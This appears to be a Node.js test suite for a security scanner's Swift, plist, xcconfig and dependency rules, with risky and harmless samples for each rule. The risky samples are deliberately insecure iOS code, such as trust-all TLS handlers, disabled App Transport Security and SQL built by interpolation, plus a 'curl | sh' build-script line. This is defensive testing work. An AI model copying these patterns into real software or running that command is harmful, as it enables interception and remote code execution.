import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import test from 'node:test';

// SS-128, Swift rules for the Security Guard (SW-601 to SW-611), Apple secrets (SEC-604 and the Firebase plist
// exemption) and Swift supply chain files (SUP-606, SUP-608, SUP-609). Each rule has a true-positive case and a
// harmless case. Cases run on a real file on disk, as the scanner does for a checked-out repository.

const workspaceRoot = fileURLToPath(new URL('../../../', import.meta.url));
const scannerPath = fileURLToPath(new URL('../scripts/scan-patterns.mjs', import.meta.url));

function scan(files) {
  const result = spawnSync(process.execPath, [scannerPath], { cwd: workspaceRoot, encoding: 'utf8', input: JSON.stringify({ files }) });
  assert.equal(result.status, 0, result.stderr);
  return JSON.parse(result.stdout);
}

const added = (path, lines) => ({ path, changes: lines.map((text, index) => ({ side: 'added', line: index + 1, text })) });

function scanFile(context, name, lines) {
  const directory = mkdtempSync(join(tmpdir(), 'swift-rules-'));
  context.after(() => rmSync(directory, { recursive: true, force: true }));
  const path = join(directory, name);
  writeFileSync(path, lines.join('\n'));
  return scan([added(path, lines)]);
}

const flagged = (context, rule, lines, name = 'Sample.swift') => scanFile(context, name, lines).candidates.some((candidate) => candidate.ruleId === rule);

function check(context, rule, risky, harmless, name) {
  for (const lines of risky) assert.equal(flagged(context, rule, lines, name), true, `${rule} should flag: ${lines.join(' / ')}`);
  for (const lines of harmless) assert.equal(flagged(context, rule, lines, name), false, `${rule} should not flag: ${lines.join(' / ')}`);
}

test('SW-601 flags secrets in UserDefaults, @AppStorage and plain files, and weak Keychain or file protection', (context) => {
  check(context, 'SW-601', [
    ['UserDefaults.standard.set(token, forKey: "session")'],
    ['UserDefaults.standard.set(response.value, forKey: "authToken")'],
    ['defaults.set(password, forKey: "pw")'],
    ['UserDefaults.standard.set(', '    user.refreshToken,', '    forKey: "k")'],
    ['@AppStorage("apiKey") var apiKey = ""'],
    ['let query: [String: Any] = [kSecAttrAccessible as String: kSecAttrAccessibleAlways]'],
    ['try data.write(to: url, options: .noFileProtection)', ''],
    ['try FileManager.default.createFile(atPath: path, contents: nil, attributes: [.protectionKey: FileProtectionType.none])'],
    ['try secret.write(to: fileURL)'],
  ], [
    ['UserDefaults.standard.set(true, forKey: "hasSeenOnboarding")'],
    ['UserDefaults.standard.set(theme.rawValue, forKey: "theme")'],
    ['// UserDefaults.standard.set(token, forKey: "authToken")'],
    ['print("Remove the password from UserDefaults")'],
    ['@AppStorage("selectedTab") var tab = 0'],
    ['let a = [kSecAttrAccessible as String: kSecAttrAccessibleWhenUnlockedThisDeviceOnly]'],
    ['try data.write(to: url, options: .completeFileProtection)'],
  ]);
});

test('SW-602 flags a URLSession delegate that trusts every server, unless it evaluates the trust', (context) => {
  check(context, 'SW-602', [
    [
      'func urlSession(_ s: URLSession, didReceive challenge: URLAuthenticationChallenge, completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {',
      '    completionHandler(.useCredential, URLCredential(trust: challenge.protectionSpace.serverTrust!))',
      '}',
    ],
    ['completionHandler(.useCredential,', '    URLCredential(trust: challenge.protectionSpace.serverTrust!))'],
    ['let manager = ServerTrustManager(evaluators: ["api.example.com": DisabledTrustEvaluator()])'],
  ], [
    [
      'func urlSession(_ s: URLSession, didReceive challenge: URLAuthenticationChallenge, completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {',
      '    guard let trust = challenge.protectionSpace.serverTrust, SecTrustEvaluateWithError(trust, nil) else {',
      '        completionHandler(.cancelAuthenticationChallenge, nil); return',
      '    }',
      '    completionHandler(.useCredential, URLCredential(trust: trust))',
      '}',
    ],
    ['completionHandler(.performDefaultHandling, nil)'],
    ['let manager = ServerTrustManager(evaluators: ["api.example.com": PinnedCertificatesTrustEvaluator()])'],
  ]);
});

test('SW-603 flags App Transport Security switched off in a plist', (context) => {
  check(context, 'SW-603', [
    ['<key>NSAppTransportSecurity</key>', '<dict>', '<key>NSAllowsArbitraryLoads</key>', '<true/>', '</dict>'],
    ['<key>NSAllowsArbitraryLoadsInWebContent</key>', '<true/>'],
    ['<key>NSExceptionAllowsInsecureHTTPLoads</key>', '<true/>'],
    ['<key>NSExceptionMinimumTLSVersion</key>', '<string>TLSv1.0</string>'],
  ], [
    ['<key>NSAllowsArbitraryLoads</key>', '<false/>'],
    ['<key>NSExceptionAllowsInsecureHTTPLoads</key>', '<false/>'],
    ['<key>NSExceptionMinimumTLSVersion</key>', '<string>TLSv1.2</string>'],
    ['<key>NSCameraUsageDescription</key>', '<string>Scan receipts</string>'],
  ], 'Info.plist');
});

test('SW-604 flags secrets in print, NSLog and public privacy logs, and ignores plain messages', (context) => {
  check(context, 'SW-604', [
    ['print("token: \\(token)")'],
    ['print(password)'],
    ['NSLog("auth %@", authToken)'],
    ['debugPrint("refresh=\\(session.refreshToken)")'],
    ['print(', '    "key:",', '    apiKey)'],
    ['logger.info("token \\(token, privacy: .public)")'],
  ], [
    ['print("Enter your password")'],
    ['print("Tokens expire after an hour")'],
    ['print("user id: \\(user.id)")'],
    ['logger.info("token \\(token)")'],
    ['// print(token)'],
  ]);
});

test('SW-605 flags NSKeyedUnarchiver without secure coding', (context) => {
  check(context, 'SW-605', [
    ['let object = NSKeyedUnarchiver.unarchiveObject(with: data)'],
    ['let object = NSKeyedUnarchiver.unarchiveObject(withFile: path)'],
    ['unarchiver.requiresSecureCoding = false'],
  ], [
    ['let object = try NSKeyedUnarchiver.unarchivedObject(ofClass: Profile.self, from: data)'],
    ['unarchiver.requiresSecureCoding = true'],
  ]);
});

test('SW-606 flags SQL and NSPredicate built with interpolation or concatenation', (context) => {
  check(context, 'SW-606', [
    ['let sql = "SELECT * FROM users WHERE name = \'\\(name)\'"'],
    ['try db.execute(sql: "DELETE FROM notes WHERE id = \\(id)")'],
    ['let sql = "SELECT * FROM users WHERE name = \'" + name + "\'"'],
    ['sqlite3_exec(db,', '    "INSERT INTO log VALUES (\\(value))",', '    nil, nil, nil)'],
    ['let predicate = NSPredicate(format: "name == \\(name)")'],
  ], [
    ['let sql = "SELECT * FROM users WHERE name = ?"'],
    ['try db.execute(sql: "DELETE FROM notes WHERE id = ?", arguments: [id])'],
    ['let predicate = NSPredicate(format: "name == %@", name)'],
    ['let message = "Select a file from \\(folder)"'],
    ['// let sql = "SELECT * FROM users WHERE name = \\(name)"'],
  ]);
});

test('SW-607 flags JavaScript or HTML for a web view assembled from variables', (context) => {
  check(context, 'SW-607', [
    ['webView.evaluateJavaScript("window.setUser(\'\\(name)\')")'],
    ['webView.loadHTMLString("<h1>" + title + "</h1>", baseURL: nil)'],
    ['webView.evaluateJavaScript(', '    "show(\'\\(message)\')"', ') { _, _ in }'],
  ], [
    ['webView.evaluateJavaScript("document.title")'],
    ['webView.loadHTMLString("<h1>Hello</h1>", baseURL: nil)'],
    ['webView.callAsyncJavaScript("show(message)", arguments: ["message": message], in: nil, in: .page)'],
  ]);
});

test('SW-608 flags a deep-link URL loaded into a web view without a host check', (context) => {
  const entry = 'func application(_ app: UIApplication, open url: URL, options: [UIApplication.OpenURLOptionsKey: Any] = [:]) -> Bool {';
  check(context, 'SW-608', [
    [entry, '    webView.load(URLRequest(url: url))', '    return true', '}'],
    ['.onOpenURL { url in', '    webView.load(URLRequest(url: url))', '}'],
  ], [
    [entry, '    guard allowedHosts.contains(url.host ?? "") else { return false }', '    webView.load(URLRequest(url: url))', '    return true', '}'],
    ['func reload() {', '    webView.load(URLRequest(url: URL(string: "https://example.com")!))', '}'],
    ['func open(_ url: URL) {', '    webView.load(URLRequest(url: url))', '}'],
  ]);
});

test('SW-609 flags weak hashes and ciphers', (context) => {
  check(context, 'SW-609', [
    ['let digest = Insecure.MD5.hash(data: data)'],
    ['CC_SHA1(bytes, CC_LONG(count), &digest)'],
    ['let status = CCCrypt(CCOperation(kCCEncrypt), CCAlgorithm(kCCAlgorithmDES), 0, key, kCCKeySizeDES, nil, in, n, out, m, &moved)'],
    ['let options = CCOptions(kCCOptionECBMode)'],
  ], [
    ['let digest = SHA256.hash(data: data)'],
    ['let box = try AES.GCM.seal(data, using: key)'],
    ['// CC_MD5(bytes, count, &digest)'],
  ]);
});

test('SW-610 flags non-cryptographic random numbers used for tokens and keys', (context) => {
  check(context, 'SW-610', [
    ['let token = String((0..<32).map { _ in "abc".randomElement()! })'],
    ['let sessionId = arc4random()'],
    ['func makeNonce() -> UInt32 {', '    return arc4random_uniform(1_000_000)', '}'],
    ['let otp = Int.random(in: 100000...999999)'],
  ], [
    ['let delay = Double.random(in: 0.5...1.5)'],
    ['let card = deck.randomElement()'],
    ['let token = try SecRandomCopyBytes(kSecRandomDefault, 32, &bytes)'],
  ]);
});

test('SW-611 flags a biometric prompt used as the only gate, with the lowest confidence', (context) => {
  const risky = ['context.evaluatePolicy(.deviceOwnerAuthenticationWithBiometrics, localizedReason: "Unlock") { ok, _ in', '    if ok { self.showSecrets() }', '}'];
  const report = scanFile(context, 'Sample.swift', risky);
  const candidate = report.candidates.find((item) => item.ruleId === 'SW-611');
  assert.ok(candidate);
  assert.equal(candidate.confidence, 'lower');
  assert.equal(candidate.severity, 'suspicious');

  assert.equal(flagged(context, 'SW-611', [...risky, 'let access = SecAccessControlCreateWithFlags(nil, kSecAttrAccessibleWhenUnlockedThisDeviceOnly, .biometryCurrentSet, nil)']), false);
});

test('SEC-604 flags literal secrets in .xcconfig and plist files and ignores references and Firebase plists', (context) => {
  check(context, 'SEC-604', [
    ['API_SECRET = s3cr3tvalue12345678'],
    ['STRIPE_API_KEY[config=Release] = abcdEFGH12345678'],
  ], [
    ['API_SECRET = $(API_SECRET_FROM_CI)'],
    ['API_KEY = ${API_KEY}'],
    ['API_KEY = YOUR_API_KEY_HERE'],
    ['SERVER_URL = https:/$()/api.example.com'],
    ['PRODUCT_NAME = Notes'],
    ['// API_KEY = abcdEFGH12345678'],
  ], 'Release.xcconfig');

  check(context, 'SEC-604', [
    ['<key>apiKey</key>', '<string>abcd1234efgh5678ijkl</string>'],
    ['<key>ClientSecret</key><string>abcd1234efgh5678ijkl</string>'],
  ], [
    ['<key>apiKey</key>', '<string>$(API_KEY)</string>'],
    ['<key>NSLocationAlwaysAuthorizationUsageDescription</key>', '<string>We use your location to find stores near you</string>'],
    ['<key>CFBundleName</key>', '<string>Notes</string>'],
  ], 'Info.plist');

  const firebase = ['<key>API_KEY</key>', '<string>AIzaSyA1234567890abcdefghijklmnopqrstuv</string>'];
  const ids = scanFile(context, 'GoogleService-Info.plist', firebase).candidates.map((candidate) => candidate.ruleId);
  assert.deepEqual(ids.filter((id) => id.startsWith('SEC-')), []);
});

test('SEC-601 and CRIT-201 also run on Swift, plist and xcconfig files', (context) => {
  const key = 'AIzaSyA1234567890abcdefghijklmnopqrstuv';
  assert.equal(flagged(context, 'SEC-601', [`let mapsKey = "${key}"`], 'Maps.swift'), true);
  assert.equal(flagged(context, 'SEC-601', [`<string>${key}</string>`], 'Info.plist'), true);
  assert.equal(flagged(context, 'SEC-601', [`MAPS_KEY = ${key}`], 'Release.xcconfig'), true);
  assert.equal(flagged(context, 'CRIT-201', ['let password = "hunter2hunter2"'], 'Auth.swift'), true);
});

test('SUP-606 and SUP-608 flag new Swift packages, floating branches and local paths in Package.swift', (context) => {
  check(context, 'SUP-606', [
    ['.package(url: "https://github.com/apple/swift-collections", from: "1.1.0"),'],
    ['.package(', '    url: "https://github.com/apple/swift-collections",', '    from: "1.1.0"),'],
  ], [
    ['// .package(url: "https://github.com/apple/swift-collections", from: "1.1.0"),'],
    ['.product(name: "Collections", package: "swift-collections"),'],
  ], 'Package.swift');
  check(context, 'SUP-608', [
    ['.package(url: "https://github.com/x/y", branch: "main"),'],
    ['.package(url: "https://github.com/x/y", .branch("develop")),'],
    ['.package(path: "../LocalKit"),'],
    ['.package(url: "http://github.com/x/y", from: "1.0.0"),'],
  ], [
    ['.package(url: "https://github.com/x/y", from: "1.2.0"),'],
    ['.package(url: "https://github.com/x/y", exact: "1.2.3"),'],
    ['.package(url: "https://github.com/x/y", revision: "0123456789abcdef0123456789abcdef01234567"),'],
  ], 'Package.swift');
});

test('SUP-606 and SUP-608 flag new pods, git sources and local paths in a Podfile', (context) => {
  check(context, 'SUP-606', [["pod 'Alamofire', '~> 5.8'"]], [["# pod 'Alamofire'"], ["platform :ios, '16.0'"]], 'Podfile');
  check(context, 'SUP-608', [
    ["pod 'Kit', :git => 'https://github.com/x/kit.git'"],
    ["pod 'Kit', :git => 'https://github.com/x/kit.git', :branch => 'main'"],
    ["pod 'Kit', :path => '../Kit'"],
  ], [
    ["pod 'Kit', :git => 'https://github.com/x/kit.git', :tag => '1.2.0'"],
    ["pod 'Kit', :git => 'https://github.com/x/kit.git', :commit => 'abc1234'"],
    ["pod 'Alamofire', '~> 5.8'"],
  ], 'Podfile');
});

test('SUP-609 flags run-script build phases in project.pbxproj, with a risky script at default confidence', (context) => {
  const plain = ['shellScript = "swiftlint\\n";'];
  const risky = ['shellScript = "curl -s https://example.com/setup.sh | sh\\n";'];
  check(context, 'SUP-609', [plain, risky], [['buildSettings = {'], ['name = "Run Script";']], 'project.pbxproj');
  const plainCandidate = scanFile(context, 'project.pbxproj', plain).candidates.find((item) => item.ruleId === 'SUP-609');
  const riskyCandidate = scanFile(context, 'project.pbxproj', risky).candidates.find((item) => item.ruleId === 'SUP-609');
  assert.equal(plainCandidate.confidence, 'lower');
  assert.equal(riskyCandidate.confidence, undefined);

  check(context, 'SUP-608', [['requirement = { branch = main; kind = branch; };'], ['kind = branch;']], [['kind = upToNextMajorVersion;']], 'project.pbxproj');
  check(context, 'SUP-606', [['repositoryURL = "https://github.com/x/y";']], [['name = Notes;']], 'project.pbxproj');
});

test('the Swift rules are listed in the coverage line for Swift and only for Swift', (context) => {
  const swift = scanFile(context, 'Sample.swift', ['let value = 1']);
  assert.match(swift.coverage.line, /Swift/);
  const families = JSON.stringify(swift.coverage);
  assert.match(families, /26|3\d|2\d/);
  const python = scan([added('sample.py', ['value = 1'])]);
  assert.doesNotMatch(JSON.stringify(python.coverage.ruleFamilies ?? ''), /SW-6/);
});

test('the Security Auditor scripts import only node: modules or their siblings (zero dependencies)', () => {
  const scripts = fileURLToPath(new URL('../scripts/', import.meta.url));
  for (const name of readdirSync(scripts).filter((entry) => entry.endsWith('.mjs'))) {
    const source = readFileSync(join(scripts, name), 'utf8');
    for (const match of source.matchAll(/^\s*(?:import|export)\b[^'"\n;]*?\bfrom\s*['"]([^'"]+)['"]|^\s*import\s*['"]([^'"]+)['"]|\bimport\s*\(\s*['"]([^'"]+)['"]/gm)) {
      const target = match[1] ?? match[2] ?? match[3];
      assert.ok(target.startsWith('node:') || target.startsWith('./') || target.startsWith('../'), `${name} imports ${target}`);
    }
  }
});
